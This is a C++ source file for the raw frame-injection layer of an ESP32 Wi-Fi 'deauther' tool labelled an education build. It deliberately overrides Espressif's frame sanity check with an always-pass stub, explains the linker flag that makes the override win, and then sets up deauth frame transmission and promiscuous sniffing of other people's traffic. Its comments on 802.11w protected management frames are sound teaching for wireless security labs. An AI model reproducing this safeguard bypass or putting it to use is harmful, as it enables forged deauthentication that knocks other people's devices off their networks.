/* ESP32 Deauther (Education Build) - raw 802.11 transmit layer */

#include "raw80211.h"

#include "config.h"
#include "utils.h"

#include <WiFi.h>
#include <esp_wifi.h>

/*
   ===== Why this function exists =====

   esp_wifi_80211_tx() runs every frame through an internal validator in
   libnet80211.a called ieee80211_raw_frame_sanity_check(). That validator
   rejects management subtypes the stack thinks you have no business
   sending - deauth (0xC0) and disassoc (0xA0) among them - and the API
   returns ESP_ERR_INVALID_ARG.

   Espressif's own docs are explicit that the check is there so their SDK
   cannot be trivially used to knock other people's clients offline. We
   define a same-named symbol here so the linker resolves the call to our
   permissive version. This is the technique every ESP32 802.11 research
   tool uses.

   IMPORTANT - this needs one linker flag to work:

       -Wl,-zmuldefs

   Without it the build stops at "multiple definition of
   ieee80211_raw_frame_sanity_check". With it the linker takes the first
   definition it saw, and sketch objects are linked ahead of the SDK
   archives, so ours wins. platformio.ini already sets it; for the Arduino
   IDE run tools/enable_injection.sh (or .bat) once. Verify it actually
   took by disassembling the symbol in the .elf - ours is 7 bytes long.

   The teaching point for students: the "protection" is a software policy
   in one vendor's driver, not anything in the 802.11 standard. Management
   frames in 802.11-2007 are unauthenticated by design, so any radio that
   can transmit at all can forge them. That is precisely why 802.11w
   (Protected Management Frames), mandatory in WPA3 and optional in WPA2,
   had to be invented. Demonstrating this on a PMF-enabled AP is the most
   valuable half of the lab: the attack simply stops working.
 */
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
    return 0;
}

namespace raw80211 {
    // ===== PRIVATE ===== //
    uint8_t current_channel = 1;
    bool    injection_ok    = false;
    float   tx_power        = DEFAULT_TX_POWER_DBM;

    /* A deauth frame addressed from a random locally-administered MAC to
       itself. It is a well-formed frame that no real station will act on,
       which makes it a safe probe for "will the driver take this at all". */
    bool selfTest() {
        uint8_t mac[6];

        macRandom(mac);

        uint8_t frame[26] = {
            0xC0, 0x00,                         // deauth
            0x00, 0x00,                         // duration
            0, 0, 0, 0, 0, 0,                   // receiver
            0, 0, 0, 0, 0, 0,                   // source
            0, 0, 0, 0, 0, 0,                   // bssid
            0x00, 0x00,                         // seq
            0x01, 0x00                          // reason
        };

        memcpy(&frame[4],  mac, 6);
        memcpy(&frame[10], mac, 6);
        memcpy(&frame[16], mac, 6);

        return esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), false) == ESP_OK;
    }

    // ===== PUBLIC ===== //
    void begin() {
        // Promiscuous RX is what lets the scanner see other people's traffic.
        // It also has to be on for the channel to be settable while an AP is up.
        esp_wifi_set_promiscuous(true);

        wifi_promiscuous_filter_t filter;
        filter.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA;
        esp_wifi_set_promiscuous_filter(&filter);

        setChannel(ADMIN_AP_CHANNEL, true);
        setTxPower(DEFAULT_TX_POWER_DBM);

        injection_ok = selfTest();
    }

    bool send(const uint8_t* frame, uint16_t len, uint8_t channel) {
        if (channel > 0) setChannel(channel, false);

        // en_sys_seq = false: we manage the sequence number ourselves so the
        // frames of one burst look like they came from a single transmitter.
        return esp_wifi_80211_tx(WIFI_IF_AP, frame, len, false) == ESP_OK;
    }

    void setChannel(uint8_t ch, bool force) {
        if (ch < CHANNEL_MIN || ch > CHANNEL_MAX) return;
        if (ch == current_channel && !force) return;

        current_channel = ch;
        esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    }

    uint8_t getChannel() {
        return current_channel;
    }

    void setTxPower(float dBm) {
        if (dBm > 20.0f) dBm = 20.0f;
        if (dBm < 2.0f)  dBm = 2.0f;

        tx_power = dBm;

        // esp_wifi_set_max_tx_power takes quarter-dBm units.
        esp_wifi_set_max_tx_power((int8_t)(dBm * 4.0f));
    }

    float getTxPower() {
        return tx_power;
    }

    bool injectionAvailable() {
        return injection_ok;
    }
}
